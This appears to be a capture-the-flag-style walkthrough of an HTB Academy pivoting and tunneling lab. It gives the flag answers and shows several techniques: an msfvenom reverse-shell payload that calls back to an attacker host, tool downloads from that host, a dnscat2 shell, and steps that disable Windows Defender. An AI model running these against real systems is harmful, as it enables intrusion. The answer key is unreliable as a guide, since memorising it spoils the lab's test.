# HTB Labs: Part 22 - Pivoting, Tunneling, and Port Forwarding - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-22-pivoting-tunneling-and-port-forwarding/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 22 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into Pivoting, Tunneling, and Port Forwarding (Tier II • Medium • Offensive). We break down the underlying mechanics of network pivoting, dynamic port forwarding, SSH tunneling (local & remote), SOCKS proxies, Chisel, Ligolo-ng, and multi-hop routing, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | Pivoting, Tunneling, and Port Forwarding |

| Official HTB Academy Track | https://academy.hackthebox.com/module/158 |

| Curriculum Tier & Difficulty | Tier II • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 22 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Pivoting Concepts: Routes offensive traffic through compromised dual-homed hosts to reach isolated internal subnets.

- SSH Port Forwarding: Masters local port forwarding (`-L`), remote reverse forwarding (`-R`), and dynamic SOCKS proxies (`-D`).

- Modern Tunneling Tools: Deploys lightweight tunneling binaries such as `chisel` and `ligolo-ng` to establish high-performance reverse tunnels.

- ProxyChains Configuration: Configures `/etc/proxychains4.conf` to seamlessly route Nmap, Metasploit, and custom scripts through multi-hop SOCKS proxies.

- Windows Native Port Forwarding: Uses `netsh interface portproxy` to redirect network traffic on compromised Windows endpoints without third-party tools.

## Executive Summary & Assessment Scope

In modern enterprise environments, critical servers and database systems reside in isolated internal subnets that are completely unreachable from the internet. Penetration testers must pivot through compromised boundary systems to interact with these internal targets.

This module delivers a comprehensive guide to network pivoting and tunneling tradecraft. We explore SSH tunnels, configure dynamic SOCKS proxies with Proxychains, deploy Chisel and Ligolo-ng for reverse tunneling, and route traffic across multi-tiered corporate networks to capture all flags.

## Hands-on Lab Walkthrough & Methodology

### Pivoting, Tunneling, and Port Forwarding

#### Technical Methodology & Exploit Execution:

```
1
ssh <username>@<target-IP>
```

and then we will be requested to enter the password.
For windows – we will use xfreerdp with the command:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```

to RDP connect to the machine.
Throughout the module, those steps will be referred as ‘login to the
Linux/Windows target machine’ (unless specified otherwise – those are the
default login commands).

### The Networking Behind Pivoting

Lab Question (Page 2): Reference the Using ifconfig output in the section reading. Which NIC is assigned a public IP address?

Flag / Answer: `eth0`

#### Technical Methodology & Exploit Execution:

‘The IP assigned to eth0 (134.122.100.200) is a publicly routable IP address.’

Lab Question: Reference the Routing Table on Pwnbox output shown in the section reading. If a packet is destined for a host with the IP address of 10.129.10.25, out of which NIC will the packet be forwarded?

Flag / Answer: `tun0`

#### Technical Methodology & Exploit Execution:

Taking a loot at the shown routing table:

A packet destined to ‘10.129.10.25’ will be forwarded to ‘tun’ 0 as the
destination IP along with the Genmask match the IP first 2 Octets.

Lab Question: Reference the Routing Table on Pwnbox output shown in the section reading. If a packet is destined for www.hackthebox.com what is the IP address of the gateway it will be sent to?

Flag / Answer: `178.62.64.1`

#### Technical Methodology & Exploit Execution:

As in the first Question of the section its established that the interface
which serves as the interface to the ‘outside world’ is ‘eth0’, checking its
routing table (first line) – the Gateway’s IP is ‘178.62.64.1’.

[img: Figure 2.1 — Lab execution and output verification (Page 2)]

### Dynamic Port Forwarding with SSH and SOCKS Tunneling

Lab Question (Page 3): You have successfully captured credentials to an external facing Web Server. Connect to the target and list the network interfaces. How many network interfaces does the target web server have? (Including the loopback interface)

Flag / Answer: `3`

#### Technical Methodology & Exploit Execution:

First, let’s ssh login to the target linux machine with the provided
credentials: ‘ubuntu:HTB_@cademy_stdnt!’.
Now on the target machine, we will run the command

```
1
ls /sys/class/net | wc -l
```

*the interfaces names are listed in the ‘/sys/class/net’. *:

Lab Question: Apply the concepts taught in this section to pivot to the internal network and use RDP (credentials: victor:pass@123) to take control of the Windows target on 172.16.5.19. Submit the contents of Flag.txt located on the Desktop.

Flag / Answer: `N1c3Piv0t`

#### Technical Methodology & Exploit Execution:

We will use proxy chains.
On the pwnbox – first let’s confirm that the proxychains forwarding through
port 9050 is enabled:
tail -4 /etc/proxychains.conf

[img: Figure 3.1 — Lab execution and output verification (Page 3)]
Figure 3.1 — Lab execution and output verification (Page 3)

[img: Figure 3.2 — Lab execution and output verification (Page 3)]
Figure 3.2 — Lab execution and output verification (Page 3)

#### Technical Methodology & Exploit Execution:

```
1
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:'pass@123' /dynamic-resolution
```

And then..

[img: Figure 4.1 — Lab execution and output verification (Page 4)]
Figure 4.1 — Lab execution and output verification (Page 4)

[img: Figure 4.2 — Lab execution and output verification (Page 4)]
Figure 4.2 — Lab execution and output verification (Page 4)

[img: Figure 4.3 — Lab execution and output verification (Page 4)]
Figure 4.3 — Lab execution and output verification (Page 4)

Let’s open the flag:

Now how the port forwarding works:
Let’s refer to our pwnbox as host1, target machine as host2 and the 172.16.5.19
as host3.
On host1 we set the port forwarding on port 9050 (we can confirm with the
command

```
1
netstat -antp | grep 9050
```

In the screenshot case – there is already established connection from
localhost:48490 → localhost:9050. The ‘48490’ is source port is the RDP source
port, of host1. That is because of the proxychains configuration.

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

[img: Figure 5.3 — Lab execution and output verification (Page 5)]
Figure 5.3 — Lab execution and output verification (Page 5)

However for a packet to get to host3, it needs to go through host2, which
already has the ssh -D flag to port 9050.
So what happens – we put the connection of xfreerdp, inside the ssh packet
being sent to host2. Host2 receives the packet in port 22, opens it – and sees
destination port 9050. So due to its configuration – it knows to forward the
internal packet (which is the xfreerdp) to host3):
Here is an illustration to illustrate the concept:

The host2 takes the payload, sees the source port 9050, and due to its ‘-D’ flag,
its configured to take that payload packet, and forward it based on the packet
specifications.

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

### Remote/Reverse Port Forwarding with SSH

Lab Question (Page 7): Which IP address assigned to the Ubuntu server Pivot host allows communication with the Windows server target? (Format: x.x.x.x)

Flag / Answer: `172.16.5.129`

#### Technical Methodology & Exploit Execution:

from the section’s guide:

We can see the IP of the ubuntu target machine which communicates with the
Windows target machine is 172.16.5.19.

Lab Question: What IP address is used on the attack host to ensure the handler is listening on all IP addresses assigned to the host? (Format: x.x.x.x)

Flag / Answer: `0.0.0.0`

#### Technical Methodology & Exploit Execution:

0.0.0.0 is the IP-code that is used to listen to all interfaces, and not
particular one.

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

### Meterpreter Tunneling & Port Forwarding

Lab Question (Page 8): What two IP addresses can be discovered when attempting a ping sweep from the Ubuntu pivot host? (Format: x.x.x.x,x.x.x.x)

Flag / Answer: `172.16.5.19,172.16.5.129`

#### Technical Methodology & Exploit Execution:

Method 1: we will use Metasploit ping sweep.
Let’s set the pivot required for the ping sweep,
We will generate on the pwnbox the required payload to arrange pivoting on
the target machine to the listening pwnbox, on port 8080:

```
1
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<attacker-IP> -f elf -o backupjob LPORT=8080
```

The payload was generated to the output ELF file ‘backupjob’.

Now, on the pwnbox let’s run Metasploit:

```
1
msfconsole
```

and then

```
1
2
3
4
use exploit/multi/handler
set lhost 0.0.0.0
set lport 8080
set payload linux/x64/meterpreter/reverse_tcp
```

and when ready:

```
1
run
```

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

Now when the Metasploit listener is running, let’s get the ‘backupjob’ payload
to the target machine via ssh and execute it:

```
1
scp backupjob ubuntu@<target-IP>:/home/ubuntu
```

Now on the target machine, let’s enable execution permissions and execute the
payload:

```
1
ls;
```

```
1
2
chmod u+x backupjob;
./backupjob;
```

And on the Metasploit – we have a session opened to the target machine:

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

[img: Figure 9.2 — Lab execution and output verification (Page 9)]
Figure 9.2 — Lab execution and output verification (Page 9)

[img: Figure 9.3 — Lab execution and output verification (Page 9)]
Figure 9.3 — Lab execution and output verification (Page 9)

[img: Figure 9.4 — Lab execution and output verification (Page 9)]
Figure 9.4 — Lab execution and output verification (Page 9)

Lab Question (Page 10): Which of the routes that AutoRoute adds allows 172.16.5.19 to be reachable from the attack host? (Format: x.x.x.x/x.x.x.x)

Flag / Answer: `172.16.5.0/255.255.254.0`

#### Technical Methodology & Exploit Execution:

```
1
run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
```

And get the found IP in that network.

Method 2: let’s ssh connect to the target machine, and in it we execute the

```
1
bash script: for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done
```

Lab Question: Which of the routes that AutoRoute adds allows 172.16.5.19 to be reachable from the attack host? (Format: x.x.x.x/x.x.x.x)

Flag / Answer: `172.16.5.0/255.255.254.0`

#### Technical Methodology & Exploit Execution:

Back to Metasploit  - let’s put our session (id 1) in the background
background

then back on the metsploit CLI, we run the commands:

```
1
2
3
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
```

```
1
run
```

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

Now back to the session:
sessions -i 1
we run

```
1
run autoroute -s 172.16.5.0/23
```

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

[img: Figure 11.2 — Lab execution and output verification (Page 11)]
Figure 11.2 — Lab execution and output verification (Page 11)

### Socat Redirection with a Reverse Shell

Lab Question (Page 12): SSH tunneling is required with Socat. True or False?

Flag / Answer: `False`

#### Technical Methodology & Exploit Execution:

‘Socat is a bidirectional relay tool that can create pipe sockets
between 2 independent network channels without needing to use SSH tunneling.’

Socat Redirection with a Bind Shell:

Lab Question: What Meterpreter payload did we use to catch the bind shell session? (Submit the full path as the answer)

Flag / Answer: `windows/x64/meterpreter/bind_tcp`

#### Technical Methodology & Exploit Execution:

From the section’s guide:

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

### SSH for Windows: plink.exe

Lab Question (Page 13): Attempt to use Plink from a Windows-based attack host. Set up a proxy connection and RDP to the Windows target (172.16.5.19) with “victor:pass@123” on the internal network. When finished, submit “I tried Plink” as the answer.

Flag / Answer: `Skipped`

#### Technical Methodology & Exploit Execution:

Skipped

### SSH Pivoting with Sshuttle

Lab Question (Optional): Try using sshuttle from Pwnbox to connect via RDP to the Windows target (172.16.5.19) with “victor:pass@123” on the internal network. Once completed type: “I tried sshuttle” as the answer.

Flag / Answer: `I tried sshuttle`

#### Technical Methodology & Exploit Execution:

Let’s start by checking if sshuttle is pre-installed on the pwnbox:

```
1
which sshuttle
```

It is.

- if it is not, it can be installed using the command:
    

```
1
sudo apt-get install sshuttle
```

 

*

When that’s done – let’s set the sshuttle pivoting, using the command

```
1
sudo sshuttle -r ubuntu@<target-IP> 172.16.5.0/23 -v and the credentials: 'ubuntu:HTB_@cademy_stdnt!'
```

[img: Figure 13.1 — Lab execution and output verification (Page 13)]
Figure 13.1 — Lab execution and output verification (Page 13)

*
*

Enter yes here.
*
*

Now we should have access to 172.16.5.19.
Now, ping will NOT work with sshuttle, so we will directly get to the RDP part:

```
1
xfreerdp /v:172.16.5.19 /u:victor /p:'pass@123' /dynamic-resolution
```

enter y for the certificate approval:

[img: Figure 14.1 — Lab execution and output verification (Page 14)]
Figure 14.1 — Lab execution and output verification (Page 14)

[img: Figure 14.2 — Lab execution and output verification (Page 14)]
Figure 14.2 — Lab execution and output verification (Page 14)

[img: Figure 14.3 — Lab execution and output verification (Page 14)]
Figure 14.3 — Lab execution and output verification (Page 14)

[img: Figure 14.4 — Lab execution and output verification (Page 14)]
Figure 14.4 — Lab execution and output verification (Page 14)

### Web Server Pivoting with Rpivot

Lab Question (Page 15): From which host will rpivot’s server.py need to be run from? The Pivot Host or Attack Host? Submit Pivot Host or Attack Host as the answer.

Flag / Answer: `Attack Host`

#### Technical Methodology & Exploit Execution:

from the section’s guide:

Lab Question: From which host will rpivot’s client.py need to be run from? The Pivot Host or Attack Host. Submit Pivot Host or Attack Host as the answer.

Flag / Answer: `Pivot Host`

#### Technical Methodology & Exploit Execution:

From the section’s guide:

Lab Question: Using the concepts taught in this section, connect to the web server on the internal network. Submit the flag presented on the home page as the answer.

Flag / Answer: `I_L0v3_Pr0xy_Ch@ins`

#### Technical Methodology & Exploit Execution:

*note – as the tool only supported by python2.7, which is obsolete –
I skipped this question. *

[img: Figure 15.1 — Lab execution and output verification (Page 15)]
Figure 15.1 — Lab execution and output verification (Page 15)

[img: Figure 15.2 — Lab execution and output verification (Page 15)]
Figure 15.2 — Lab execution and output verification (Page 15)

### Port Forwarding with Windows Netsh

Lab Question (Page 16): Using the concepts covered in this section, take control of the DC (172.16.5.19) using xfreerdp by pivoting through the Windows 10 target host. Submit the approved contact’s name found inside the “VendorContacts.txt” file located in the “Approved Vendors” folder on Victor’s desktop (victor’s credentials: victor:pass@123) . (Format: 1 space, not case-sensitive)

Flag / Answer: `Jim Flipflop`

#### Technical Methodology & Exploit Execution:

first, let’s RDP login to the target windows machine using the
provided credentials: ‘htb-student:HTB_@cademy_stdnt!’.
In the machine, open cmd as administrator, and run the netsh (which is
preinstalled on the windows target machine), using the command:
netsh.exe interface portproxy add v4tov4 listenport=8080
listenaddress=`<target-IP>` connectport=3389
connectaddress=172.16.5.19

then we can confirm the port forwarding using the command:
netsh.exe interface portproxy show v4tov4

There is port forwarding.

Back on the pwnbox, let’s xfreerdp to the 172.16.5.19 – via RDP login to
`<target-IP>`:8080 (as established in the port forwarding), using the provided
credentials: ‘victor:pass@123’:

```
1
xfreerdp /v:<target-IP>:8080 /u:victor /p:pass@123 /dynamic-resolution
```

[img: Figure 16.1 — Lab execution and output verification (Page 16)]
Figure 16.1 — Lab execution and output verification (Page 16)

after making ‘y’ for certificate – we are in:

Let’s open the ‘Approved Vendors’ → ‘VendorsContants.txt’:

[img: Figure 17.1 — Lab execution and output verification (Page 17)]
Figure 17.1 — Lab execution and output verification (Page 17)

[img: Figure 17.2 — Lab execution and output verification (Page 17)]
Figure 17.2 — Lab execution and output verification (Page 17)

### DNS Tunneling with Dnscat2

Lab Question (Page 18): Using the concepts taught in this section, connect to the target and establish a DNS Tunnel that provides a shell session. Submit the contents of C:\Users\htb-student\Documents\flag.txt as the answer.

Flag / Answer: `AC@tinth3Tunnel`

#### Technical Methodology & Exploit Execution:

First, let’s RDP login to the target windows machine using the
provided credentials ‘htb-student:HTB_@cademy_stdnt!’

Then, we will download Dnscat2 to the pwnbox and set the server, and
dnscat2-powershell client, to the target machine
On the pwnbox, when downloaded/git clones the repository, run the following
commands:

```
1
2
3
cd dnscat2/server/
sudo gem install bundler
sudo bundle install
```

then start the server with the command:

```
1
sudo ruby dnscat2.rb --dns host=<attacker-IP>,port=53,domain=inlanefreight.local --no-cache
```

[img: Figure 18.1 — Lab execution and output verification (Page 18)]
Figure 18.1 — Lab execution and output verification (Page 18)

#### Technical Methodology & Exploit Execution:

```
1
iwr -uri http://<attacker-IP>:8080/dnscat2.ps1 -outfile
```

dnscat2.ps1
to get the dnscat2.ps1 to the windows target machine, when that’s done: let’s
activate it:

```
1
2
3
Import-Module .\dnscat2.ps1

Start-Dnscat2 -DNSserver 10.10.14.80 -Domain inlanefreight.local -PreSharedSecret `<secret>` -Exec cmd
```

Where `<secret>` is the same secret value given in the server initialization (it
changes for every server initialization):

And we got session on the server:

[img: Figure 19.1 — Lab execution and output verification (Page 19)]
Figure 19.1 — Lab execution and output verification (Page 19)

[img: Figure 19.2 — Lab execution and output verification (Page 19)]
Figure 19.2 — Lab execution and output verification (Page 19)

[img: Figure 19.3 — Lab execution and output verification (Page 19)]
Figure 19.3 — Lab execution and output verification (Page 19)

Let select the session:
window -i 1

when the session is established – we can type for the flag:

```
1
type C:\Users\htb-student\Documents\flag.txt
```

[img: Figure 20.1 — Lab execution and output verification (Page 20)]
Figure 20.1 — Lab execution and output verification (Page 20)

[img: Figure 20.2 — Lab execution and output verification (Page 20)]
Figure 20.2 — Lab execution and output verification (Page 20)

### SOCKS5 Tunneling with Chisel

Lab Question (Page 21): Using the concepts taught in this section, connect to the target and establish a SOCKS5 Tunnel that can be used to RDP into the domain controller (172.16.5.19, victor:pass@123). Submit the contents of C:\Users\victor\Documents\flag.txt as the answer.

Flag / Answer: `Th3$eTunne1$@rent8oring!`

#### Technical Methodology & Exploit Execution:

First, let’s ssh login to the target linux machine with the provided
credentials: ‘ubuntu:HTB_@cademy_stdnt!’.

Now, let’s download ‘Chisel’ v1.7.4’ pivoting tool to the pwnbox.
We save the file as ‘chisel.gz’, and decompress it using the command:
gunzip chisel.gz

and we get an ELF executable ‘chisel’, let’s get it to the target machine via ssh:

```
1
scp chisel ubuntu@<target-IP>:~/
```

Now the chisel file is on the target machine, let’s grant it owner execution
permissions, and run it as server:

```
1
2
chmod u+x chisel
./chisel server -v -p 1234 --socks5
```

[img: Figure 21.1 — Lab execution and output verification (Page 21)]
Figure 21.1 — Lab execution and output verification (Page 21)

[img: Figure 21.2 — Lab execution and output verification (Page 21)]
Figure 21.2 — Lab execution and output verification (Page 21)

[img: Figure 21.3 — Lab execution and output verification (Page 21)]
Figure 21.3 — Lab execution and output verification (Page 21)

Now as the chisel server is running on the target machine, let’s initiate the chisel
client on the pwnbox:

```
1
2
chmod u+x chisel
./chisel client -v <target-IP>:1234 socks
```

It started a tunnel through port 1080. Let’s configure the
‘/etc/proxychains.conf’ accordingly:

```
1
sudo nano /etc/proxychains.conf
```

and inside the file comment the current configuration and add:
‘socks5 127.0.0.1 1080’

Save with ‘ctrl + X’ the proxychains configuration file.

[img: Figure 22.1 — Lab execution and output verification (Page 22)]
Figure 22.1 — Lab execution and output verification (Page 22)

[img: Figure 22.2 — Lab execution and output verification (Page 22)]
Figure 22.2 — Lab execution and output verification (Page 22)

Now let’s use proxychains to RDP login to the windows machine ‘172.16.5.19’
within the internal network:

```
1
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123 /dynamic-resolution
```

- enter yes for the certificate approval. *

However we seek the flag in the Documents folder, not the Desktop:

[img: Figure 23.1 — Lab execution and output verification (Page 23)]
Figure 23.1 — Lab execution and output verification (Page 23)

[img: Figure 23.2 — Lab execution and output verification (Page 23)]
Figure 23.2 — Lab execution and output verification (Page 23)

### ICMP Tunneling with SOCKS

Lab Question (Page 24): Using the concepts taught thus far, connect to the target and establish an ICMP tunnel. Pivot to the DC (172.16.5.19, victor:pass@123) and submit the contents of C:\Users\victor\Downloads\flag.txt as the answer.

Flag / Answer: `N3Tw0rkTunnelV1sion!`

#### Technical Methodology & Exploit Execution:

I skipped this question as the ‘ptunnel-ng’ compilation on the pwnbox
was not compatible with the target machine after transfer (ELF compiled in
pwnbox and transferred to target machine). maybe compiling it on another VM
with the correct kernel/distribution works, but its too much effort for too little
gain… (and unlike chisel, downloading here older version won’t work).

### RDP and SOCKS Tunneling with SocksOverRDP

Lab Question (Page 25): Use the concepts taught in this section to pivot to the Windows server at 172.16.6.155 (jason:WellConnected123!). Submit the contents of Flag.txt on Jason’s Desktop.

Flag / Answer: `H0pping@roundwithRDP!`

#### Technical Methodology & Exploit Execution:

Before we start with the question – let’s stablish our network
environment:
We have the pwnbox, which can connect to the target machine ‘WIN10PIV’
(let’s call it target machine 1), which can connect to a network ‘172.16.5.x’ –
let’s refer to it as internal network 1 (its IP there is ‘172.16.5.150’).
In internal network 1 there is a second target machine – ‘172.16.5.19’ -  ‘DC01’,
which is member of both target network 1, and another internal network –
‘172.16.6.x’, on IP ‘172.16.6.19’. we will refer the ‘172.16.6.x’ network ‘internal
network 2’. And we will refer the ‘DC01’ machine ‘target machine 2’.
In the internal network 2 there is a third target machine, whose IP is
‘172.16.6.155’, we will refer that machine as target machine 3

First, let’s RDP login to the target windows machine 1 using the provided
credentials ‘htb-student:HTB_@cademy_stdnt!’.
Now, let’s download the tool ‘Proxifier Portable Binary’, and get it to the target
machine 1:
Let’s initiate python server on the pwnbox:

```
1
python -m http.server 8080
```

and download the file on the htb-student/Documents on the target machine 1:

```
1
iwr -uri http://<attacker-IP>:8080/SocksOverRDP-x64.zip -outfile SocksOverRDP-x64.zip
```

Now, before we proceed, we need to make some modifications to the target
machine security settings.

Go to the side panel and search for ‘security’ – then select ‘Windows Security’:

→ In it, go to ‘Virus & threat protection’

→ scroll down it in:

To ‘Manage settings’.
→ in it, disable the ‘Real-time protection’

[img: Figure 26.1 — Lab execution and output verification (Page 26)]
Figure 26.1 — Lab execution and output verification (Page 26)

[img: Figure 26.2 — Lab execution and output verification (Page 26)]
Figure 26.2 — Lab execution and output verification (Page 26)

[img: Figure 26.3 — Lab execution and output verification (Page 26)]
Figure 26.3 — Lab execution and output verification (Page 26)

→ and further down scroll down to Exclusions:

Select ‘Add or remove exclusions’
→ ‘Add an exclusion’:

→ folder

And we select our username folder:
‘C:\Users\htb-student’:

[img: Figure 27.1 — Lab execution and output verification (Page 27)]
Figure 27.1 — Lab execution and output verification (Page 27)

[img: Figure 27.2 — Lab execution and output verification (Page 27)]
Figure 27.2 — Lab execution and output verification (Page 27)

[img: Figure 27.3 — Lab execution and output verification (Page 27)]
Figure 27.3 — Lab execution and output verification (Page 27)

[img: Figure 27.4 — Lab execution and output verification (Page 27)]
Figure 27.4 — Lab execution and output verification (Page 27)

#### Technical Methodology & Exploit Execution:

regsvr32.exe SocksOverRDP-Plugin.dll

We get success message.

Next, let’s open the Remote Desktop Connection tool (‘mstsc.exe’):

[img: Figure 28.1 — Lab execution and output verification (Page 28)]
Figure 28.1 — Lab execution and output verification (Page 28)

[img: Figure 28.2 — Lab execution and output verification (Page 28)]
Figure 28.2 — Lab execution and output verification (Page 28)

[img: Figure 28.3 — Lab execution and output verification (Page 28)]
Figure 28.3 — Lab execution and output verification (Page 28)

[img: Figure 28.4 — Lab execution and output verification (Page 28)]
Figure 28.4 — Lab execution and output verification (Page 28)

And enter the second target IP (from the section’s guide) – ‘172.16.6.155’:

We will get this prompt:

We will be prompted for credentials, we will give the provided credentials
‘victor:pass@123’, and select ‘yes’ for the warning:

[img: Figure 29.1 — Lab execution and output verification (Page 29)]
Figure 29.1 — Lab execution and output verification (Page 29)

[img: Figure 29.2 — Lab execution and output verification (Page 29)]
Figure 29.2 — Lab execution and output verification (Page 29)

[img: Figure 29.3 — Lab execution and output verification (Page 29)]
Figure 29.3 — Lab execution and output verification (Page 29)

[img: Figure 29.4 — Lab execution and output verification (Page 29)]
Figure 29.4 — Lab execution and output verification (Page 29)

And here we are (target machine 2):

First, that’s not our flag.. (this flag is from earlier question..)
Anyway, in the SocksOverRDP folder there was an executable as well, we need
to transfer it to the second target machine.

For that we will download to the pwnbox ‘server.exe’ (exe version of the
‘python -m http.server’ command)
(it will download a zip, unzip it, enter the extracted directory – ‘server.exe’ is in
it. (I also copied the file to ‘~’ (user’s home directory) for convenience)).

We need to get ‘server.exe’ from the pwnbox to the first target machine:

```
1
python -m http.server 8080
```

```
1
iwr -uri http://<attacker-IP>:8080/server.exe -outfile
```

server.exe

Observe that the path is the ‘SocksOverRDP-x64’ path, as we will need the
‘server.exe’ and ‘SocksOverRDP-Server.exe’ be in the same folder:

[img: Figure 30.1 — Lab execution and output verification (Page 30)]
Figure 30.1 — Lab execution and output verification (Page 30)

[img: Figure 30.2 — Lab execution and output verification (Page 30)]
Figure 30.2 — Lab execution and output verification (Page 30)

First let’s check the first target machine IP on the internal network:

That would be ‘172.16.5.150’.

Now its time to run the server.exe:
.\server.exe
It will run on default port 8000

And let’s go the second target machine to download the ‘SocksOverRDP-
Server.exe’.
Let’s open powershell on victor’s Documents folder, and download the
executable:

```
1
iwr -uri http://172.16.5.150:8000/SocksOverRDP-Server.exe -outfile SocksOverRDP-Server.exe
```

*do notice the port here is 800, the default port for server.exe. *
When downloaded – we run the SocksOverRDP-Server.exe:
.\SocksOverRDP-Server.exe

[img: Figure 31.1 — Lab execution and output verification (Page 31)]
Figure 31.1 — Lab execution and output verification (Page 31)

[img: Figure 31.2 — Lab execution and output verification (Page 31)]
Figure 31.2 — Lab execution and output verification (Page 31)

[img: Figure 31.3 — Lab execution and output verification (Page 31)]
Figure 31.3 — Lab execution and output verification (Page 31)

[img: Figure 31.4 — Lab execution and output verification (Page 31)]
Figure 31.4 — Lab execution and output verification (Page 31)

[img: Figure 31.5 — Lab execution and output verification (Page 31)]
Figure 31.5 — Lab execution and output verification (Page 31)

Back to target machine one (the original target machine) – let’s confirm port
forwarding is in place:

```
1
netstat -antb | findstr 1080
```

Good, there is port forwarding on port 1080. But we do not yet have direct
access from target machine 1 to the second internal network.
For that we will use a second tool – ‘Proxifier’, we will download the windows
version:

→ and select the zip file to download

On the pwnbox, get transfer it to target machine 1:

```
1
python -m http.server 8080
```

and download the file to Documents directory (oh htb-student)

```
1
iwr -uri http://<attacker-IP>:8080/ProxifierPE.zip -outfile
```

ProxifierPE.zip

[img: Figure 32.1 — Lab execution and output verification (Page 32)]
Figure 32.1 — Lab execution and output verification (Page 32)

[img: Figure 32.2 — Lab execution and output verification (Page 32)]
Figure 32.2 — Lab execution and output verification (Page 32)

[img: Figure 32.3 — Lab execution and output verification (Page 32)]
Figure 32.3 — Lab execution and output verification (Page 32)

when done, we extract the zip and open powershell within the extracted
directory:
in it we execute the tool:
.\Proxifier.exe

It will open a trial box:

Select ‘Continue evaluation’.
And the application is opened:

We go for ‘Profile’ → ‘Proxy Servers…’:

[img: Figure 33.1 — Lab execution and output verification (Page 33)]
Figure 33.1 — Lab execution and output verification (Page 33)

[img: Figure 33.2 — Lab execution and output verification (Page 33)]
Figure 33.2 — Lab execution and output verification (Page 33)

[img: Figure 33.3 — Lab execution and output verification (Page 33)]
Figure 33.3 — Lab execution and output verification (Page 33)

From this point forward I tried to establish the rule, and pivot RDP to the target
machine 3 but it didn’t work, so I got frustrated and simply RDP’s to target
machine 3 from target machine 2 (where this is no pivoting) to obtain the flag…
Either way I recommend to use ‘Ligolo-ng’ to establish pivot or double pivot
(the guide to do it is in ‘Attacking Enterprise Networks’ writeup, page 100). Ligolo is far better because not only it allows direct communication to the
target machine 3 from target machine 1, but from even the pwnbox (which is
another layer).
**

### Capstone: Skills Assessment

Lab Question (Page 35): Once on the webserver, enumerate the host for credentials that can be used to start a pivot or tunnel to another host in the network. In what user’s directory can you find the credentials? Submit the name of the user as the answer.

Flag / Answer: `webadmin`

#### Technical Methodology & Exploit Execution:

we are provided with a target machine but with no provided way to
access it. We are only told that there is webshell in the target machine. Let’s
start nmap to see what OS it is and what services it runs:

```
1
nmap <target-IP> -sV
```

As we are told that there is a webshell in the target machine, that must be in
the http port (80) – let’s access it with the browser:

Let’s ‘ls’ the home directory to see what user we have on the system:

[img: Figure 35.1 — Lab execution and output verification (Page 35)]
Figure 35.1 — Lab execution and output verification (Page 35)

[img: Figure 35.2 — Lab execution and output verification (Page 35)]
Figure 35.2 — Lab execution and output verification (Page 35)

Lab Question (Page 36): Submit the credentials found in the user’s home directory. (Format: user:password)

Flag / Answer: `mlefay:Plain Human work!`

#### Technical Methodology & Exploit Execution:

let’s open the second file found in the previous question:

```
1
cat /home/webadmin/for-admin-eyes-only
```

[img: Figure 36.1 — Lab execution and output verification (Page 36)]
Figure 36.1 — Lab execution and output verification (Page 36)

[img: Figure 36.2 — Lab execution and output verification (Page 36)]
Figure 36.2 — Lab execution and output verification (Page 36)

[img: Figure 36.3 — Lab execution and output verification (Page 36)]
Figure 36.3 — Lab execution and output verification (Page 36)

Lab Question (Page 37): Enumerate the internal network and discover another active host. Submit the IP address of that host as the answer.

Flag / Answer: `172.16.5.35`

#### Technical Methodology & Exploit Execution:

let’s start by using the found ‘id_rsa’ to ssh login to ‘webmaster’.
For convenience, it can be downloaded here.
Anyway let’s paste the file’s content within a file called ‘id_rsa’ in the pwnbox,
and set its permissions mode to 600 (only file’s owner can read):

```
1
2
echo '<file's content>' > id_rsa
chmod 600 id_rsa
```

then we can use the private key to ssh connect to the private machine:

```
1
ssh -i id_rsa webmaster@<target-IP>
```

We are in.
First let’s confirm our target network address
route -n

[img: Figure 37.1 — Lab execution and output verification (Page 37)]
Figure 37.1 — Lab execution and output verification (Page 37)

[img: Figure 37.2 — Lab execution and output verification (Page 37)]
Figure 37.2 — Lab execution and output verification (Page 37)

[img: Figure 37.3 — Lab execution and output verification (Page 37)]
Figure 37.3 — Lab execution and output verification (Page 37)

Lab Question (Page 38): Use the information you gathered to pivot to the discovered host. Submit the contents of C:\Flag.txt as the answer.

Flag / Answer: `S1ngl3-Piv07-3@sy-Day`

#### Technical Methodology & Exploit Execution:

we need to investigate the ‘172.16.5.35’ machine that was found (we
will refer to it as target machine 2), as the target machine 1 does not has
‘nmap’, we will have to establish pivot so we can access the target machine 2
directly from the pwnbox. We will use a tool not covered on the module –
‘Ligolo’.
